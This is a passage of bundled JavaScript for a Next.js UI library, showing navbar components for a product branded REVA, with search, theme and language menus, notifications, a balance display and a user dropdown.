                    children: logo || /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(RevaLogo, {})
                }),
                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                    className: "hidden md:flex",
                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenu, {
                        children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuList, {
                            children: items.map(function(item, index) {
                                return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavbarItem, {
                                    item: item,
                                    pathname: pathname
                                }, index);
                            })
                        })
                    })
                }),
                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("div", {
                    className: "flex flex-1 items-center justify-end gap-2",
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("div", {
                            className: "hidden md:flex items-center gap-2 mr-2",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Camera, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                            className: "sr-only",
                                            children: "Camera"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Sofa, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                            className: "sr-only",
                                            children: "Room"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Phone, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                            className: "sr-only",
                                            children: "Phone"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.PenLine, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                            className: "sr-only",
                                            children: "Pen"
                                        })
                                    ]
                                })
                            ]
                        }),
                        showSearch && /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                            className: "relative hidden md:flex",
                            children: isSearchOpen ? /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("form", {
                                onSubmit: handleSearch,
                                className: "relative",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(Input, {
                                        type: "search",
                                        placeholder: "Search...",
                                        className: "h-9 w-[200px] lg:w-[300px]",
                                        value: searchQuery,
                                        onChange: function(e) {
                                            return setSearchQuery(e.target.value);
                                        }
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                        type: "button",
                                        variant: "ghost",
                                        size: "icon",
                                        className: "absolute right-0 top-0",
                                        onClick: function() {
                                            return setIsSearchOpen(false);
                                        },
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.X, {
                                                className: "h-4 w-4"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                                className: "sr-only",
                                                children: "Close search"
                                            })
                                        ]
                                    })
                                ]
                            }) : /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                variant: "ghost",
                                size: "icon",
                                onClick: function() {
                                    return setIsSearchOpen(true);
                                },
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Search, {
                                        className: "h-5 w-5"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                        className: "sr-only",
                                        children: "Search"
                                    })
                                ]
                            })
                        }),
                        showLanguageSelector && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                        variant: "ghost",
                                        size: "sm",
                                        className: "gap-1 text-sm font-medium",
                                        children: [
                                            languages.current,
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.ChevronDown, {
                                                className: "h-4 w-4"
                                            })
                                        ]
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuContent, {
                                    align: "end",
                                    children: languages.options.map(function(language) {
                                        return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onLanguageChange === null || onLanguageChange === void 0 ? void 0 : onLanguageChange(language.value);
                                            },
                                            children: language.label
                                        }, language.value);
                                    })
                                })
                            ]
                        }),
                        showThemeToggle && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        children: [
                                            isDark ? /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Sun, {
                                                className: "h-5 w-5"
                                            }) : /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Moon, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                                className: "sr-only",
                                                children: "Toggle theme"
                                            })
                                        ]
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuContent, {
                                    align: "end",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("light");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Sun, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Light"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("dark");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Moon, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Dark"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("system");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Settings, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "System"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("contrast");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Bell, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "High Contrast"
                                            ]
                                        })
                                    ]
                                })
                            ]
                        }),
                        showNotifications && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                            variant: "ghost",
                            size: "icon",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Bell, {
                                    className: "h-5 w-5"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                    className: "sr-only",
                                    children: "Notifications"
                                })
                            ]
                        }),
                        showMessages && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                            variant: "ghost",
                            size: "icon",
                            className: "relative",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.MessageSquare, {
                                    className: "h-5 w-5"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(Badge, {
                                    className: "absolute -right-1 -top-1 h-5 w-5 rounded-full p-0 flex items-center justify-center",
                                    children: "3"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                    className: "sr-only",
                                    children: "Messages"
                                })
                            ]
                        }),
                        showBalance && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("div", {
                            className: "hidden items-center gap-2 md:flex",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Wallet, {
                                    className: "h-4 w-4"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("span", {
                                    className: cn("text-sm font-medium", balance < 0 ? "text-destructive" : ""),
                                    children: [
                                        balance > 0 ? "+" : "",
                                        balance.toLocaleString()
                                    ]
                                })
                            ]
                        }),
                        showCreateButton && /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(Button, {
                            className: "bg-black hover:bg-black/90 text-white",
                            children: "Create"
                        }),
                        showUserMenu && user && /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        className: "rounded-full",
                                        children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Avatar, {
                                            className: "h-8 w-8",
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(AvatarImage, {
                                                    src: user.image,
                                                    alt: user.name || "User"
                                                }),
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(AvatarFallback, {
                                                    children: user.initials || "U"
                                                })
                                            ]
                                        })
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuContent, {
                                    align: "end",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuLabel, {
                                            children: [
                                                user.name && /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("p", {
                                                    children: user.name
                                                }),
                                                user.email && /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("p", {
                                                    className: "text-xs text-muted-foreground",
                                                    children: user.email
                                                })
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuSeparator, {}),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.User, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Profile"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Settings, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Settings"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(DropdownMenuSeparator, {}),
                                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(DropdownMenuItem, {
                                            onClick: onLogout,
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.LogOut, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Log out"
                                            ]
                                        })
                                    ]
                                })
                            ]
                        })
                    ]
                })
            ]
        })
    });
}
function NavbarItem(param) {
    var item = param.item, pathname = param.pathname;
    if (item.children) {
        return /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(NavigationMenuItem, {
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuTrigger, {
                    children: item.title
                }),
                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuContent, {
                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("ul", {
                        className: "grid w-[400px] gap-3 p-4 md:w-[500px] md:grid-cols-2 lg:w-[600px]",
                        children: item.children.map(function(child) {
                            return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("li", {
                                className: "row-span-3",
                                children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuLink, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(import_link3.default, {
                                        href: child.href || "#",
                                        className: "flex h-full w-full select-none flex-col justify-end rounded-md bg-gradient-to-b from-muted/50 to-muted p-6 no-underline outline-none focus:shadow-md",
                                        children: [
                                            child.icon,
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                                                className: "mb-2 mt-4 text-lg font-medium",
                                                children: child.title
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("p", {
                                                className: "text-sm leading-tight text-muted-foreground",
                                                children: child.description
                                            })
                                        ]
                                    })
                                })
                            }, child.title);
                        })
                    })
                })
            ]
        });
    }
    return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuItem, {
        children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_link3.default, {
            href: item.href || "#",
            legacyBehavior: true,
            passHref: true,
            children: /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(NavigationMenuLink, {
                className: cn(navigationMenuTriggerStyle(), pathname === item.href && "bg-accent text-accent-foreground", item.disabled && "cursor-not-allowed opacity-60"),
                children: item.title
            })
        })
    });
}
function MobileNavItem2(param) {
    var item = param.item, pathname = param.pathname;
    var _React14_useState = _sliced_to_array(React14.useState(false), 2), isOpen = _React14_useState[0], setIsOpen = _React14_useState[1];
    if (item.children) {
        return /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("div", {
            className: "flex flex-col",
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("button", {
                    className: "flex items-center justify-between py-2 text-base font-medium",
                    onClick: function() {
                        return setIsOpen(!isOpen);
                    },
                    children: [
                        item.title,
                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.ChevronDown, {
                            className: cn("h-4 w-4 transition-transform", isOpen && "rotate-180")
                        })
                    ]
                }),
                isOpen && /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                    className: "ml-4 mt-2 flex flex-col gap-2",
                    children: item.children.map(function(child) {
                        return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_link3.default, {
                            href: child.href || "#",
                            className: cn("py-2 text-sm", pathname === child.href && "font-medium text-primary", child.disabled && "cursor-not-allowed opacity-60"),
                            children: child.title
                        }, child.title);
                    })
                })
            ]
        });
    }
    return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_link3.default, {
        href: item.href || "#",
        className: cn("py-2 text-base font-medium", pathname === item.href && "text-primary", item.disabled && "cursor-not-allowed opacity-60"),
        children: item.title
    });
}
var defaultNavItems = [
    {
        title: "About",
        href: "/about"
    },
    {
        title: "Pricing",
        href: "/pricing"
    },
    {
        title: "Contact",
        href: "/contact"
    }
];
// src/components/new-navbar/new-navbar.tsx
var React15 = __toESM(require("react"));
var import_link5 = __toESM(require("next/link"));
var import_navigation3 = require("next/navigation");
var import_lucide_react8 = require("lucide-react");
// src/components/new-navbar/reva-logo-dark.tsx
var import_next_themes4 = require("next-themes");
var import_image4 = __toESM(require("next/image"));
var import_link4 = __toESM(require("next/link"));
var import_jsx_runtime25 = require("react/jsx-runtime");
function RevaLogo2() {
    var resolvedTheme = (0, import_next_themes4.useTheme)().resolvedTheme;
    var isDarkTheme = resolvedTheme === "dark";
    return /* @__PURE__ */ (0, import_jsx_runtime25.jsx)(import_link4.default, {
        href: "/",
        className: "flex items-center",
        children: isDarkTheme ? /* @__PURE__ */ (0, import_jsx_runtime25.jsx)(import_image4.default, {
            src: "/images/reva-logo.svg",
            alt: "REVA",
            width: 141,
            height: 27,
            className: "h-5 w-auto",
            priority: true
        }) : /* @__PURE__ */ (0, import_jsx_runtime25.jsx)(import_image4.default, {
            src: "/images/reva-logo-dark.svg",
            alt: "REVA",
            width: 160,
            height: 31,
            className: "h-5 w-auto",
            priority: true
        })
    });
}
// src/components/new-navbar/new-navbar.tsx
var import_jsx_runtime26 = require("react/jsx-runtime");
function NewNavbar(param) {
    var logo = param.logo, _param_items = param.items, items = _param_items === void 0 ? defaultNavItems2 : _param_items, _param_showSearch = param.showSearch, showSearch = _param_showSearch === void 0 ? false : _param_showSearch, _param_showThemeToggle = param.showThemeToggle, showThemeToggle = _param_showThemeToggle === void 0 ? true : _param_showThemeToggle, _param_showLanguageSelector = param.showLanguageSelector, showLanguageSelector = _param_showLanguageSelector === void 0 ? false : _param_showLanguageSelector, _param_showUserMenu = param.showUserMenu, showUserMenu = _param_showUserMenu === void 0 ? true : _param_showUserMenu, _param_showBalance = param.showBalance, showBalance = _param_showBalance === void 0 ? false : _param_showBalance, _param_showCreateButton = param.showCreateButton, showCreateButton = _param_showCreateButton === void 0 ? false : _param_showCreateButton, _param_showNotifications = param.showNotifications, showNotifications = _param_showNotifications === void 0 ? false : _param_showNotifications, _param_showMessages = param.showMessages, showMessages = _param_showMessages === void 0 ? false : _param_showMessages, _param_balance = param.balance, balance = _param_balance === void 0 ? 0 : _param_balance, user = param.user, _param_languages = param.languages, languages = _param_languages === void 0 ? {
        current: "Eng",
        options: [
            {
                label: "English",
                value: "en"
            },
            {
                label: "Fran\xE7ais",
                value: "fr"
            },
            {
                label: "Espa\xF1ol",
                value: "es"
            }
        ]
    } : _param_languages, onThemeToggle = param.onThemeToggle, onLanguageChange = param.onLanguageChange, onLogout = param.onLogout, onSearch = param.onSearch, className = param.className, _param_isDark = param.isDark, isDark = _param_isDark === void 0 ? false : _param_isDark;
    var pathname = (0, import_navigation3.usePathname)();
    var _React15_useState = _sliced_to_array(React15.useState(false), 2), isSearchOpen = _React15_useState[0], setIsSearchOpen = _React15_useState[1];
    var _React15_useState1 = _sliced_to_array(React15.useState(""), 2), searchQuery = _React15_useState1[0], setSearchQuery = _React15_useState1[1];
    var handleSearch = function(e) {
        e.preventDefault();
        if (onSearch) {
            onSearch(searchQuery);
        }
        setIsSearchOpen(false);
    };
    return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("header", {
        className: cn("fixed top-0 z-50 w-full border-b bg-background/80 backdrop-blur-lg shadow-sm navbar-glass", className),
        children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("div", {
            className: "flex p-4 justify-between w-full h-16 items-center",
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Sheet, {
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(SheetTrigger, {
                            asChild: true,
                            children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                variant: "ghost",
                                size: "icon",
                                className: "mr-2 md:hidden",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Menu, {
                                        className: "h-5 w-5"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                        className: "sr-only",
                                        children: "Toggle menu"
                                    })
                                ]
                            })
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(SheetContent, {
                            side: "left",
                            className: "pr-0",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                                    className: "px-7",
                                    children: logo || /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(RevaLogo2, {})
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                                    className: "mt-8 flex flex-col gap-4",
                                    children: items.map(function(item, index) {
                                        return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(MobileNavItem3, {
                                            item: item,
                                            pathname: pathname
                                        }, index);
                                    })
                                })
                            ]
                        })
                    ]
                }),
                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                    className: "mr-4 hidden md:flex",
                    children: logo || /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(RevaLogo2, {})
                }),
                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                    className: "hidden md:flex",
                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenu, {
                        children: /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavigationMenuList, {
                            children: items.map(function(item, index) {
                                return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(NavbarItem2, {
                                    item: item,
                                    pathname: pathname
                                }, index);
                            })
                        })
                    })
                }),
                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("div", {
                    className: "flex items-center justify-end gap-2",
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("div", {
                            className: "hidden md:flex items-center gap-2 mr-2",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Camera, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                            className: "sr-only",
                                            children: "Camera"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Sofa, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                            className: "sr-only",
                                            children: "Room"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Phone, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                            className: "sr-only",
                                            children: "Phone"
                                        })
                                    ]
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                    variant: "ghost",
                                    size: "icon",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.PenLine, {
                                            className: "h-5 w-5"
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                            className: "sr-only",
                                            children: "Pen"
                                        })
                                    ]
                                })
                            ]
                        }),
                        showSearch && /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("div", {
                            className: "relative hidden md:flex",
                            children: isSearchOpen ? /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("form", {
                                onSubmit: handleSearch,
                                className: "relative",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(Input, {
                                        type: "search",
                                        placeholder: "Search...",
                                        className: "h-9 w-[200px] lg:w-[300px]",
                                        value: searchQuery,
                                        onChange: function(e) {
                                            return setSearchQuery(e.target.value);
                                        }
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                        type: "button",
                                        variant: "ghost",
                                        size: "icon",
                                        className: "absolute right-0 top-0",
                                        onClick: function() {
                                            return setIsSearchOpen(false);
                                        },
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.X, {
                                                className: "h-4 w-4"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                                className: "sr-only",
                                                children: "Close search"
                                            })
                                        ]
                                    })
                                ]
                            }) : /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                variant: "ghost",
                                size: "icon",
                                onClick: function() {
                                    return setIsSearchOpen(true);
                                },
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Search, {
                                        className: "h-5 w-5"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                        className: "sr-only",
                                        children: "Search"
                                    })
                                ]
                            })
                        }),
                        showLanguageSelector && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                        variant: "ghost",
                                        size: "sm",
                                        className: "gap-1 text-sm font-medium",
                                        children: [
                                            languages.current,
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.ChevronDown, {
                                                className: "h-4 w-4"
                                            })
                                        ]
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuContent, {
                                    align: "end",
                                    children: languages.options.map(function(language) {
                                        return /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onLanguageChange === null || onLanguageChange === void 0 ? void 0 : onLanguageChange(language.value);
                                            },
                                            children: language.label
                                        }, language.value);
                                    })
                                })
                            ]
                        }),
                        showThemeToggle && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenu, {
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(DropdownMenuTrigger, {
                                    asChild: true,
                                    children: /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                                        variant: "ghost",
                                        size: "icon",
                                        children: [
                                            isDark ? /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Sun, {
                                                className: "h-5 w-5"
                                            }) : /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Moon, {
                                                className: "h-5 w-5"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                                className: "sr-only",
                                                children: "Toggle theme"
                                            })
                                        ]
                                    })
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuContent, {
                                    align: "end",
                                    children: [
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("light");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Sun, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Light"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("dark");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Moon, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Dark"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("glass");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Glasses, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "Glass"
                                            ]
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(DropdownMenuItem, {
                                            onClick: function() {
                                                return onThemeToggle === null || onThemeToggle === void 0 ? void 0 : onThemeToggle("system");
                                            },
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Settings, {
                                                    className: "mr-2 h-4 w-4"
                                                }),
                                                "System"
                                            ]
                                        })
                                    ]
                                })
                            ]
                        }),
                        showNotifications && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                            variant: "ghost",
                            size: "icon",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Bell, {
                                    className: "h-5 w-5"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                    className: "sr-only",
                                    children: "Notifications"
                                })
                            ]
                        }),
                        showMessages && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)(Button, {
                            variant: "ghost",
                            size: "icon",
                            className: "relative",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.MessageSquare, {
                                    className: "h-5 w-5"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(Badge, {
                                    className: "absolute -right-1 -top-1 h-5 w-5 rounded-full p-0 flex items-center justify-center",
                                    children: "3"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)("span", {
                                    className: "sr-only",
                                    children: "Messages"
                                })
                            ]
                        }),
                        showBalance && /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("div", {
                            className: "hidden items-center gap-2 md:flex",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsx)(import_lucide_react8.Wallet, {
                                    className: "h-4 w-4"
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime26.jsxs)("span", {
                                    className: "text-sm font-medium text-green-600",
                                    children: [
                                        "+",
